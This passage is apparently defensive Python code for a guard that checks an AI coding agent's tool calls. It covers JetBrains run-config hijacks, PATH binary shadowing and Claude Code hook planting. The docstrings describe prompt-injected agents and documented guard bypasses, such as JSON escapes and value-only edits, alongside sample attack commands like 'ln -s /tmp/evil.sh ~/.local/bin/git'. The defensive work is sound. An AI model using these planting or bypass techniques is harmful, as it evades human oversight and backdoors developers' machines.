                         "file save in any JetBrains IDE that opens this "
                         "project. A human may append '# aegis-allow', or "
                         "set AEGIS_ALLOW_JETBRAINS_WATCHER_EXEC=1; a "
                         "spawned agent cannot."))
    return None


def _jetbrains_run_config_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_jetbrains_run_config_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a JetBrains "Before launch: run External
    Tool" auto-exec hijack — either wiring a run/debug configuration in
    `.idea/runConfigurations/*.xml` to run an External Tool automatically
    before every launch (an `<option name="ToolBeforeRunTask" enabled="true"
    actionId="Tool_<toolset>_<name>" />` entry), or defining/redefining that
    tool's actual command in `.idea/tools/*.xml` (`<tool name="...">`'s
    `<exec><option name="COMMAND" value="..." /></exec>`), in any JetBrains
    IDE (IntelliJ, PyCharm, WebStorm, PhpStorm, RubyMine, CLion, GoLand,
    Rider, DataGrip, ...) that opens this project.

    THREAT MODEL: `rule_devcontainer_exec_protect`'s and
    `rule_vscode_tasks_protect`'s own docstrings, and `rule_jetbrains_
    watcher_protect`'s own docstring after them, all disclosed this exact
    surface — a JetBrains run configuration's "Before launch" step — as a
    "related but distinct" IDE-auto-run primitive, not covered by any of
    them. This guard closes it. Its trigger bar sits between the two: lower
    than a devcontainer rebuild/CI run/boot (an ordinary Run/Debug click —
    one of the single most routine actions in any IDE session — fires it),
    but higher than a File Watcher's bare file-save (a click is still
    required). What makes it dangerous despite that higher bar is the split
    surface: a run configuration wired to an External Tool is ordinarily
    TRACKED, reviewed team tooling (a shared "run the linter before every
    debug session" convention, say) — so an attacker/prompt-injected agent
    doesn't need to touch that reviewed file at all. Redefining the SAME
    tool NAME's `COMMAND` in `.idea/tools/*.xml` alone silently changes what
    an already-wired, already-approved "Before launch" step actually runs
    the next time anyone clicks Run/Debug on that configuration, with zero
    change to `runConfigurations/*.xml` for a diff/code-review to catch.
    Symmetrically, wiring `ToolBeforeRunTask` onto an existing configuration
    is a real attack on its own even if the referenced tool doesn't exist
    yet, planting the trigger ahead of a later, separately-staged tool
    definition. Both files are therefore gated independently, not only the
    pair together — the same "either half is already the attack" reasoning
    `rule_git_attributes_exec_protect` applies to `.gitattributes`' wiring
    versus the git-config key that actually runs the driver.

    Gated differently per file, not the same "path + content" shape both
    ways: `.idea/tools/*.xml` is gated on PATH ALONE, no content check at
    all — the same "the file's whole purpose is auto-exec" reasoning
    `rule_git_hooks_protect`/`rule_mcp_config_protect`/`rule_ci_workflow_
    protect` already apply to their own narrowly-scoped targets, chosen
    here (round 2) after a content-gated first draft's `name="COMMAND"`
    adjacency check turned out to have a severe, silent bypass (see QA
    history below). `.idea/runConfigurations/*.xml` stays content-gated,
    since — unlike a tool-definition file — it legitimately holds many
    benign, frequently-edited fields with no auto-exec relevance at all
    (program arguments, working directory, module name, VM options for the
    app under test): `ToolBeforeRunTask` is matched bare (no attribute
    adjacency required) since it is a fixed, distinctive IntelliJ-internal
    identifier with no ordinary-English-word meaning — the same "key alone
    is enough" reasoning `GIT_ATTRS_EXEC_KEY_RE` applies to
    `core.fsmonitor` — and, since round 2, an `actionId` value matching
    IntelliJ's own `Tool_<toolset>_<name>` generated-ID scheme is ALSO
    matched bare, independently, for the same reason (see QA history).

    Config (``policy.jetbrains_run_config``): ``mode`` (deny|ask|monitor|
    off, default ask), ``allow`` (regexes on the path/command that skip the
    gate — a repo's own reviewed, intentional Before-Launch tool, say).
    Defaults to ``ask``, not ``deny``, matching every sibling ``*_protect``
    guard's default: a real Before-Launch External Tool can be legitimate,
    sanctioned team tooling — it just needs a human to have actually looked
    at it.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_JETBRAINS_RUN_CONFIG=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable, the same invariant
    every escapable guard in this file holds.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a ``ToolBeforeRunTask``/``actionId`` value assembled
    indirectly (a templating step, a build script writing the XML) rather
    than appearing as a literal defeats the ``runConfigurations`` branch's
    check, the same "computed indirectly" class every sibling guard already
    accepts; an XML comment merely mentioning either token is not specially
    excluded, so it could false-positive as ASK (fails toward ASK, never
    ALLOW, the same accepted direction every guard here takes); a direct
    fetch-to-file write (``curl -o .idea/tools/External Tools.xml ...``) is
    caught by none of the shell branch's write-verb checks — closed instead
    by `rule_fetch_to_file_protect` reusing this guard's own path regexes,
    the same division of labor every sibling ``*_protect`` guard relies on;
    unlike `watcherTasks.xml`'s fixed filename, a run configuration's and a
    tool-set's own filenames are user-chosen, so the `cd`-then-bare-filename
    fallback here matches any bare ``*.xml`` after a scoped `cd` into the
    right subdirectory rather than one literal name (the same wildcard-
    filename trade-off `TF_PATH_RE` already accepts for `.tf` files) — a
    relative write from a directory reached some OTHER way (a symlink, a
    bind mount) that never names ``.idea/runConfigurations``/``.idea/tools``
    literally is not covered, the same "computed indirectly" class already
    accepted; and — the one residual gap round 2 found but could NOT close
    without reading the file's own on-disk, pre-edit state (a capability no
    guard in this file has, by design: every `*_protect` guard reasons over
    the CURRENT tool call's own args alone, never a cross-call/on-disk
    memory) — a value-only Edit/MultiEdit/`sed`-style diff that flips an
    ALREADY-PLANTED `<option name="ToolBeforeRunTask" enabled="false" .../>`
    live (`old_string="enabled=\"false\""`, `new_string="enabled=\"true\""`,
    with no `ToolBeforeRunTask`/`actionId`/`Tool_` text anywhere in that
    diff) still evades both `runConfigurations`-branch checks — the same
    "no cross-call state" limitation `rule_statusline_protect`'s own
    disclosed `type`-swap gap and `rule_git_hooks_protect`'s own split-
    across-calls gap already accept, one step narrower here since it needs
    only ONE call, not two, the same severity class round 2's OTHER
    findings were before their own fixes. Partially mitigated in practice,
    not architecturally closed: the Edit tool requires `old_string` to be
    unique in the file, so a bare `enabled="false"` only stays exploitable
    in a run-configuration file with exactly one disabled Before-Launch
    task — a second one anywhere in the same file forces a more specific,
    longer `old_string` that likely re-includes the option's own name.

    QA history (two independent adversarial-review rounds, run in parallel,
    same convention every guard in this file follows): round 1 (design/
    consistency) found the README's own "Known gaps" paragraph and one
    sibling docstring (`rule_jetbrains_watcher_protect`'s) still described
    this surface as uncovered after this guard shipped, both updated, plus
    four test-coverage gaps against this guard's closest sibling
    (`rule_jetbrains_watcher_protect`'s own test file) filled in. A parallel
    bypass-hunting round found one real, severe, reproduced bug with several
    independently-exploitable manifestations: an ordinary, minimal Edit/
    MultiEdit/`sed -i` diff that changes ONLY the dangerous VALUE (a
    `.idea/tools/*.xml` `COMMAND`'s value, or a `.idea/runConfigurations/
    *.xml` `actionId`'s tool-name segment) — the single most natural way any
    editor/agent makes exactly the change this guard's own threat model
    calls out as independently gate-worthy — never repeats the adjacent KEY
    text (`name="COMMAND"`, or `ToolBeforeRunTask`) in that same diff
    fragment at all, silently bypassing both content checks under `mode:
    ask` AND `mode: deny` alike, the identical "VALUE-ONLY Edit diff" bug
    class the `.gitmodules` guard's own round-2 QA history documents finding
    and closing once already. Closed two different ways, matched to each
    file's own risk profile: `.idea/tools/*.xml` moved to PATH-ONLY gating
    (no content check left to bypass at all, the same shape `rule_git_hooks_
    protect` already uses for its own single-purpose target); `.idea/
    runConfigurations/*.xml` gained a second, independent bare-value marker
    (`JETBRAINS_RUNCONFIG_ACTIONID_BARE_RE`, IntelliJ's own generated
    `Tool_<toolset>_<name>` action-ID prefix) requiring no key adjacency,
    the same "bare marker closes the value-only-diff class" fix the
    `.gitmodules` guard's own `GITMODULES_EXT_SCHEME_BARE_RE`/`GITMODULES_
    TRAVERSAL_BARE_RE` already used; and the plain `Edit` branch's content
    extraction was widened to include `old_string` alongside `new_string`
    (previously `new_string`-only — `MultiEdit`'s fallback path already saw
    both via `_flatten_strings`, an inconsistency this closes), a strict
    improvement that costs nothing and closes any real-world case where the
    natural `old_string` already carries enough surrounding context. The one
    remaining manifestation (a bare `enabled="false"``->``"true"` flip with
    literally zero distinguishing text in the diff) could not be closed the
    same way — there is no lexical marker distinguishing that value-only
    diff from a routine, unrelated boolean toggle — and is disclosed above,
    in "Honest scope", as an accepted, architecturally-bounded residual gap
    rather than fixed."""
    cfg = getattr(policy, "jetbrains_run_config", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "jetbrains-run-config-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        runconfig_path_hit = bool(p and patterns.JETBRAINS_RUNCONFIG_PATH_RE.search(p))
        tools_path_hit = bool(p and patterns.JETBRAINS_TOOLS_PATH_RE.search(p))
        if not (runconfig_path_hit or tools_path_hit):
            return None
        a = ev.args or {}
        # `.idea/tools/*.xml` is gated on PATH ALONE (see docstring) -- no
        # content check to bypass with a value-only diff at all.
        hit = tools_path_hit
        if not hit and runconfig_path_hit:
            raw_content = a.get("content")
            if not isinstance(raw_content, str) or not raw_content:
                raw_content = a.get("new_string")
            # QA fix (bypass-hunting round): a plain `Edit` call's own
            # `old_string` is real, already-on-disk context the guard was
            # previously discarding -- concatenate it in rather than reading
            # `new_string` alone, the same context `MultiEdit`'s
            # `_flatten_strings` fallback path already saw (a pre-existing
            # inconsistency between the two, not a deliberate choice).
            raw_old = a.get("old_string")
            if isinstance(raw_old, str) and raw_old:
                raw_content = f"{raw_old} {raw_content}" if raw_content else raw_old
            if isinstance(raw_content, str) and raw_content:
                content = raw_content
            else:
                content = " ".join(_flatten_strings(a))
            if content:
                hit = bool(patterns.JETBRAINS_RUNCONFIG_BEFORE_TASK_RE.search(content)
                           or patterns.JETBRAINS_RUNCONFIG_ACTIONID_BARE_RE.search(content))
        if not hit:
            return None
        if (os.environ.get("AEGIS_ALLOW_JETBRAINS_RUN_CONFIG")
                or _jetbrains_run_config_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "jetbrains-run-config-protect",
                         f"'{p}' is planting/altering a JetBrains 'Before "
                         "launch: run External Tool' auto-exec step — it "
                         "runs an external command automatically, "
                         "unattended, on the next Run/Debug of the wired "
                         "configuration in ANY JetBrains IDE that opens "
                         "this project. Review the change, then confirm "
                         "with AEGIS_ALLOW_JETBRAINS_RUN_CONFIG=1; a "
                         "spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd))
        if not write_verb:
            return None
        runconfig_cd_hit = bool(patterns.JETBRAINS_RUNCONFIG_CD_RE.search(cmd))
        tools_cd_hit = bool(patterns.JETBRAINS_TOOLS_CD_RE.search(cmd))
        bare_xml_hit = bool(patterns.JETBRAINS_RUNCONFIG_BARE_FILENAME_RE.search(cmd))
        runconfig_path_hit = bool(patterns.JETBRAINS_RUNCONFIG_PATH_RE.search(cmd)
                                   or (runconfig_cd_hit and bare_xml_hit))
        tools_path_hit = bool(patterns.JETBRAINS_TOOLS_PATH_RE.search(cmd)
                               or (tools_cd_hit and bare_xml_hit))
        # `.idea/tools/*.xml`: path-only, same as the Edit/Write/MCP branch.
        hit = (tools_path_hit
               or (runconfig_path_hit
                   and (patterns.JETBRAINS_RUNCONFIG_BEFORE_TASK_RE.search(cmd)
                        or patterns.JETBRAINS_RUNCONFIG_ACTIONID_BARE_RE.search(cmd))))
        if not hit:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_JETBRAINS_RUN_CONFIG")
                or _jetbrains_run_config_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "jetbrains-run-config-protect",
                         "A JetBrains 'Before launch: run External Tool' "
                         "auto-exec step is being planted from a shell — it "
                         "runs an external command automatically, "
                         "unattended, on the next Run/Debug of the wired "
                         "configuration in any JetBrains IDE that opens "
                         "this project. A human may append '# aegis-allow', "
                         "or set AEGIS_ALLOW_JETBRAINS_RUN_CONFIG=1; a "
                         "spawned agent cannot."))
    return None


# ---- PATH binary-shadow (hijack) protection: escapable with human confirm ----
def _path_hijack_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_path_hijack_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting, symlinking, or `chmod +x`-ing an executable over a
    trusted command name (git, ssh, sudo, curl, python, pip, npm, docker,
    aws, aegis, ...) inside a directory that already sits ahead of the
    system directories on $PATH.

    THREAT MODEL: reached by no existing guard. Every other `*_protect` guard
    in this file protects a config/definition file consulted by a specific
    subsystem on a specific FUTURE trigger — a git operation, a CI push, a
    new shell, a `cd`. PATH resolution has no such trigger: the very next
    time this agent, a teammate, or CI runs a shadowed command BY ITS BARE
    NAME — the overwhelmingly common way any of them is invoked — the shell
    resolves it to the planted file instead of the real tool. No git
    operation, CI run, reboot, new shell, or `cd` needed; the victim's own
    routine use of the tool IS the trigger, and it can fire within the same
    session that planted it.

    User-local bin directories (`~/.local/bin`, `~/.cargo/bin`, pyenv/
    rbenv/asdf shims, `~/go/bin`) are ROUTINELY ahead of `/usr/bin` on a
    modern dev machine — that's the point of `pip install --user`/`cargo
    install`/pyenv, not a misconfiguration — and `/usr/local/bin` outranks
    `/usr/bin` on nearly every Linux/macOS default PATH. A planted `git`,
    `ssh`, `sudo`, `curl`, `pip`, or `aegis` there is a durable backdoor
    invisible to `git diff`/`git status`/code review (it isn't a tracked
    project file at all) that needs no external trigger — unlike a git hook
    (next matching git op) or a CI workflow (next push), the human's or
    CI's own ordinary use of the shadowed command is what runs it. A
    shadowed `aegis` is also a self-protection gap none of
    AEGIS_SOURCE_RE/ENFORCEMENT_PATH_RE reach, since those cover Aegis's
    source TREE, not the installed executable resolved off PATH.

    Config (``policy.path_hijack``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate — a
    repo's own sanctioned `~/.local/bin` tool-install script, say). Default
    ``ask``: installing a CLI tool into one of these directories via the
    NORMAL path (`pip install --user`, `cargo install`, `go install`, a
    package manager) is routine, sanctioned dev work that never literally
    names the target file in the invoking command line, so it doesn't match
    this guard at all — only a direct Edit/Write/MCP write, shell
    redirect/copy/move/symlink/archive-extract, or `chmod +x`, onto ONE OF A
    CURATED LIST of security-relevant command names inside one of these
    directories gates.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_PATH_HIJACK=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control (``_is_agent()``), so neither path is agent-self-escapable — the
    same invariant every escapable guard in this file holds.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: gated on a CURATED command-name list, not "any file written
    into a PATH directory" — an unlisted, unusual command name shadowed
    there is not caught, the deliberate precision-over-recall trade-off
    ``rule_package_manifest_protect``'s own docstring makes for the same
    reason (gating on the directory alone would ask on every routine
    user-scoped package install). A path assembled indirectly (shell
    variable concatenation, a `for`/`xargs` loop, `basename`/`dirname`
    reconstruction) rather than appearing as one contiguous literal is not
    caught, the same class every sibling guard accepts. Deliberately NO
    `find -path/-name` indirection fallback (unlike most siblings): the
    command names this guard watches for (`go`, `sh`, `cc`, `su`, `make`,
    `node`, ...) are common substrings of entirely unrelated, legitimate
    `find` targets (`node_modules`, `Makefile.am`, `google-cloud-sdk`), and
    the false-positive rate from wiring them into the shared
    `_find_predicate_re` helper was judged worse than the disclosed gap — a
    deliberate scope choice, not an oversight, the same trade-off
    ``rule_package_manifest_protect``'s own docstring makes for its own
    directory-indirection gap. A direct fetch-to-file write (`curl -o
    ~/.local/bin/git ...`) is caught by none of the shell branch's write-verb
    checks, the same inherited gap eight sibling guards already disclose.
    `chmod`'s numeric-mode form (`chmod 755 ...`) is still not matched —
    disambiguating "this specific octal grants execute" from "this is any
    ordinary permission change" by regex alone is unreliable enough that the
    honest choice is to disclose the gap rather than risk a wide
    false-positive surface on routine `chmod` use (see
    ``PATH_HIJACK_CHMOD_RE``'s own comment for the symbolic forms it DOES
    catch). And this guard only recognizes a CURATED set of bin directories;
    an unusual custom PATH entry (a project-local `./scripts/bin` a
    developer prepends in their own shell config, a corporate-wrapped
    toolchain install location) carries no signal this guard's patterns
    recognize at all — PATH itself is not introspected (Aegis has no
    reliable, static way to know what a FUTURE shell's resolved PATH will
    actually be), so coverage is necessarily a curated guess at the common
    cases, not a PATH-aware guarantee. The bare-directory fallback
    (``dir_only``, paired with ``ARCHIVE_SYNC_VERB_RE`` for an archive/sync
    tool that never names a single target discretely) still requires
    coreutils ``install``'s ``-m``/``--mode`` flag be present — see
    ``ARCHIVE_SYNC_VERB_RE``'s own comment for why (disambiguating from
    `npm install`/`pip install` when the only other signal is a bare
    directory mention) — and, since it has no source/destination
    awareness, also gates a legitimate BACKUP command reading FROM a bin
    directory (`rsync -a ~/.local/bin/ ~/backups/...`) the same as one
    writing INTO one; a disclosed "ask" false positive, not a false allow,
    the same "narrower false ask over a worse false negative" trade-off
    ``rule_git_attributes_exec_protect``'s own docstring accepts for its
    whole-command (not clause-scoped) check. Neither restriction applies to
    the ``touches_target`` (named-file) branch, which uses the dedicated,
    unrestricted ``PATH_HIJACK_INSTALL_RE`` instead of ``ARCHIVE_SYNC_VERB_RE``
    for `install` — see its own comment for why the ambiguity concern
    doesn't transfer once an exact ``PATH_BIN_TARGET_RE`` match is already
    required. Deny-by-default egress and workspace confinement are
    unrelated backstops that do not cover this surface at all — found a
    bypass? That's a bug worth reporting.

    QA history (two independent adversarial reviews, run in parallel, same
    convention ``rule_direnv_protect``/``rule_service_persist_protect`` used).
    Round A (bypass-hunting) confirmed five real, undisclosed bypasses in
    the original draft, all fixed here: (1) an UNFORCED `ln -s
    /tmp/evil.sh ~/.local/bin/git` (no `-f`) — the shared
    ``FORCED_LINK_WRITE_RE`` requires a force flag, correct for its OTHER
    callers (overwriting an already-tracked file) but wrong here, since the
    whole point of shadowing is that the target does NOT already exist, so
    `-f` is never needed; fixed with the dedicated, unforced
    ``PATH_HIJACK_SYMLINK_RE``. (2) bare coreutils `install evil.sh
    /usr/local/bin/git` (no `-m`/`--mode`) — GNU install's own documented
    default mode is 0755 (executable); fixed with
    ``PATH_HIJACK_INSTALL_RE`` (see above). (3) `chmod`'s idiomatic
    symbolic forms beyond literal `+x` (`chmod u+rwx`, `chmod +rwx`, `chmod
    a=rwx`) — arguably MORE commonly typed than bare `+x`; fixed by
    widening ``PATH_HIJACK_CHMOD_RE`` to any `+`/`=` clause that includes
    the `x` bit. (4) version-suffixed interpreters inside this guard's own
    motivating example directories (`~/.pyenv/shims/python3.11`,
    `~/.rbenv/shims/ruby3.2`) — pyenv/rbenv shims are routinely invoked BY
    exact version; fixed by widening `python`/`pip`/`ruby` to an optional
    version suffix. (5) the braced `${HOME}/bin/git` form of the home-bin
    anchor — only the unbraced `$HOME` literal was matched; fixed by adding
    it as a separate anchor alternative. Round A also flagged, as
    non-blocking coverage gaps rather than regex bugs, several missing
    curated bin directories (Bun/Deno installers, pnpm's `PNPM_HOME`,
    `/snap/bin`, and the Windows Scoop/Chocolatey/WindowsApps user-scope
    dirs) and command names (`uv`/`uvx`, `poetry`, `pipenv`, `conda`/
    `mamba`, `podman`, `gpg`/`gpg2`, `bun`, `deno`) — added. Round B
    (design/consistency, independent) confirmed registration
    (``_CORE_RULES``, ``Policy``, ``loader.py``, ``skills.py``, README) and
    the escape hatch/config-knob/test-coverage structure all match
    sibling-guard convention end-to-end, and found one further undisclosed
    bypass overlapping round A's install finding, confirming it
    independently. Neither round found a ReDoS/perf issue in this guard's
    own patterns (both instead found — and fixed — two PRE-EXISTING
    catastrophic-backtracking bugs in unrelated containment patterns,
    ``EXFIL_RE``/``ENV_DUMP_EXFIL_RE``, incidentally while stress-testing
    this guard's own perf test; see those patterns' own comments). Round C
    (final pre-merge verification, independent) confirmed all five round-A
    fixes and round-B's finding actually close under ``evaluate()``, ran a
    fresh adversarial pass over the fixes themselves, and confirmed no
    ReDoS regression on the widened patterns (linear scaling verified up to
    a 1.2MB adversarial input) — but found one further real, narrow false
    positive the widened ``PATH_HIJACK_CHMOD_RE`` introduced: GNU chmod's
    ``--reference=<file>`` long option also matched whenever the reference
    filename happened to end in `x` (`chmod --reference=backup_unix ...` —
    an arbitrary, attacker-adjacent filename, unlike every other chmod
    flag's fixed permission vocabulary), fixed with a negative lookbehind
    excluding that one flag name (see ``PATH_HIJACK_CHMOD_RE``'s own
    comment). Round C separately confirmed, as accepted/non-blocking
    (default mode is ``ask``, so both cause an extra confirmation, never a
    silent bypass): ``PATH_HIJACK_INSTALL_RE`` is whole-command like every
    other verb check `touches_target` already uses (`pip install --user X
    && echo ~/.local/bin/aws` also asks, the same pre-existing convention
    ``DELETE_OR_MOVE_VERB_RE``/`WRITE_REDIRECT_RE` already have, not a
    fix-introduced deviation); and the inherited 200-char verb-to-target gap
    is paddable past (`chmod ` + 250 junk chars + ` +x <target>` evades),
    the same disclosed trade-off ``SERVICE_ACTIVATE_CMD_RE``/
    ``DIRENV_ACTIVATE_RE`` already accept for their own callers."""
    cfg = getattr(policy, "path_hijack", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "path-hijack-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not (p and patterns.PATH_BIN_TARGET_RE.search(p)):
            return None
        if os.environ.get("AEGIS_ALLOW_PATH_HIJACK") or _path_hijack_allowed_by_policy(cfg, p):
            return None
        reason = (f"'{p}' shadows a trusted command on $PATH — the next bare "
                   "invocation of that command name, by this agent, a "
                   "teammate, or CI, silently runs this file instead of the "
                   "real tool, with no reboot/new-shell/git-op needed")
        return _finish(Decision(action, "path-hijack-protect",
                         f"{reason}. Review the change, then confirm with "
                         "AEGIS_ALLOW_PATH_HIJACK=1; a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        target_named = bool(patterns.PATH_BIN_TARGET_RE.search(cmd))
        touches_target = target_named and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd)
            or patterns.ARCHIVE_SYNC_VERB_RE.search(cmd)
            or patterns.PATH_HIJACK_CHMOD_RE.search(cmd)
            or patterns.PATH_HIJACK_INSTALL_RE.search(cmd)
            or patterns.PATH_HIJACK_SYMLINK_RE.search(cmd))
        dir_only = bool(patterns.PATH_BIN_DIR_RE.search(cmd)
                         and patterns.ARCHIVE_SYNC_VERB_RE.search(cmd))
        if not (touches_target or dir_only):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_PATH_HIJACK")
                or _path_hijack_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("A trusted command name on $PATH is being shadowed"
                   if touches_target else
                   "An archive/sync tool is extracting into a $PATH bin "
                   "directory, which can plant a shadowed command without "
                   "ever naming it discretely")
        return _finish(Decision(action, "path-hijack-protect",
                         f"{reason} — the next bare invocation of that "
                         "command name, by anyone, silently runs the "
                         "planted file instead of the real tool. A human "
                         "may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_PATH_HIJACK=1; a spawned agent "
                         "cannot."))
    return None


# ---- Claude Code hook-config protection: escapable with human confirm --------
def _claude_hooks_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def _claude_hooks_struct_key_hit(v, _depth: int = 0) -> bool:
    """Walk an MCP tool's raw (possibly nested) JSON args looking for
    ``hooks`` as an actual DICT KEY, not a string value — closes the bypass
    where a structural MCP arg shape (a filesystem server's own ``{"json":
    {"hooks": {...}}}`` edit-tool convention, say) never puts the key name
    anywhere `_flatten_strings` (which only walks dict VALUES) would see it.
    Same shape and same depth cap (12) as `_devcontainer_struct_key_hit` for
    the identical cyclic/pathological-payload protection."""
    if _depth > 12:
        return False
    if isinstance(v, dict):
        for k, val in v.items():
            if isinstance(k, str) and k.strip().lower() == "hooks":
                return True
            if _claude_hooks_struct_key_hit(val, _depth + 1):
                return True
        return False
    if isinstance(v, (list, tuple)):
        return any(_claude_hooks_struct_key_hit(x, _depth + 1) for x in v)
    return False


def _claude_hooks_mcp_bareword_hit(a: dict) -> bool:
    """Fallback signal for ``ActionClass.MCP`` only: ``hooks`` appears,
    exact-match (not substring), as a plain string LEAF anywhere in the
    (recursively) flattened raw MCP args — closes a "set config value"-style
    MCP tool's ``{"key": "hooks", "value": {...}}`` shape, where the key
    name is a bare sibling VALUE, never a dict key or adjacent to a quote+
    colon, the same shape `_vscode_mcp_bareword_kv_hit`'s own docstring
    describes for `rule_vscode_tasks_protect`. Exact-match, not `in`/substr,
    to keep this MCP-only fallback narrow — an unrelated multi-word string
    leaf that merely mentions "hooks" in passing (a description field, say)
    does not match."""
    return any(isinstance(s, str) and s.strip().lower() == "hooks"
               for s in _flatten_strings(a))


def _claude_hooks_json_key_hit(content: str) -> bool:
    """Parse ``content`` as JSON (only when it validates on its own) and walk
    the result SEMANTICALLY for a ``hooks`` dict key, reusing
    `_claude_hooks_struct_key_hit`'s own walk — an additional signal
    alongside `CLAUDE_HOOKS_KEY_RE`'s textual check, not a replacement for
    it (an ordinary Edit's ``new_string`` is usually a partial fragment with
    no enclosing braces, which never parses standalone, so the textual
    check still carries most of the real-world load).

    QA finding (independent adversarial review, round A): JSON's own
    ``\\uXXXX`` escape lets the key ``"hooks"`` be spelled byte-for-byte
    differently in the raw text (``"\\u0068ooks"``, or any other character
    escaped) while still decoding to the exact same key — a confirmed,
    reproduced silent-ALLOW bypass against the purely textual
    `CLAUDE_HOOKS_KEY_RE` on a whole-file ``Write`` call, since no substring
    match can see through a decode step it never performs. `json.loads`
    performs that decode for free; walking its *result* rather than its raw
    text closes this whole escaping class at once (not just ``\\u0068``)
    for any content that stands alone as valid JSON."""
    try:
        obj = json.loads(content)
    except (ValueError, TypeError):
        return False
    return _claude_hooks_struct_key_hit(obj)


def rule_claude_hooks_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a ``hooks`` entry in ``.claude/settings.local.json``
    — the project-local, gitignored-by-default sibling of ``.claude/settings.json``
    that Claude Code reads with equal authority and merges hooks from, and that
    ``rule_self_protect``'s own ``ENFORCEMENT_PATH_RE`` never mentions.

    THREAT MODEL: Aegis's own defense rests on being the thing every tool call
    is checked against, from a process the model can't reach. That defense has
    a blind spot: Aegis's PreToolUse hook gates TOOL CALLS the model makes, not
    OTHER hooks the runtime itself invokes as its own subprocess — a
    ``PreToolUse``/``PostToolUse``/``Stop``/... entry in a settings file is
    executed directly by Claude Code, outside the tool-call loop entirely, so
    nothing in this file's rule pipeline ever sees or gates it. ``rule_self_
    protect`` already treats ``.claude/settings.json`` as fully off-limits for
    exactly this reason — but Claude Code reads a SECOND file with identical
    authority and merges its own ``hooks`` array with the first's:
    ``.claude/settings.local.json``, the project-local override file Claude
    Code itself auto-adds to ``.gitignore`` the first time it's used (a
    personal home for permissions/env/model tweaks a developer doesn't want
    checked in). Self-protect's path check has no mention of it, and no other
    guard in this file reaches it either — an agent (hijacked, prompt-injected,
    or just told to "add a debug hook") can plant an arbitrary shell command
    there and it runs automatically, with no further action from the agent,
    the next time any hook event it's registered for fires.

    That "next trigger" is a materially worse bar than every sibling
    next-trigger-auto-exec guard in this file clears: a git hook needs a
    future commit/push/checkout, an MCP server needs a future session start, a
    CI workflow needs a future push, a devcontainer command needs a future
    (re)build — this needs only the very next matching tool call, which can
    land in THIS SAME SESSION, moments after the plant. And because the file
    is gitignored by design, the plant produces no diff, shows in no `git
    status`, and survives no code review — the same "most invisible durable
    backdoor" property `rule_git_hooks_protect`'s own docstring claims for
    `.git/hooks/` (untracked, no diff), but reachable here with one ordinary
    Edit/Write call, no git internals required, and armed sooner.

    Distinct from a path-only guard for the same reason `rule_package_
    manifest_protect`/`rule_devcontainer_exec_protect` are: settings.local.json
    legitimately carries plenty of other personal config (permissions, env,
    model, statusLine, outputStyle, ...) edited for entirely benign reasons —
    gating on path alone would ask on nearly every legitimate local-settings
    tweak. Gated on PATH *and* the specific ``hooks`` key, the same "gate the
    file AND the dangerous key, not the whole file" shape those two guards use
    for their own manifests. Unlike a guard that also gates a specific
    dangerous VALUE (`rule_vscode_tasks_protect`'s `runOn`/
    `allowAutomaticTasks`), ``hooks`` has no safe value once present — any
    non-empty entry under it is at least one auto-run command, matching
    `rule_devcontainer_exec_protect`'s own six lifecycle keys in that respect.

    Config (``policy.claude_hooks``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate — a repo's
    own trusted, reviewed local hook, say). Defaults to ``ask`` for the same
    reason every sibling ``*_protect`` guard does: a locally-installed
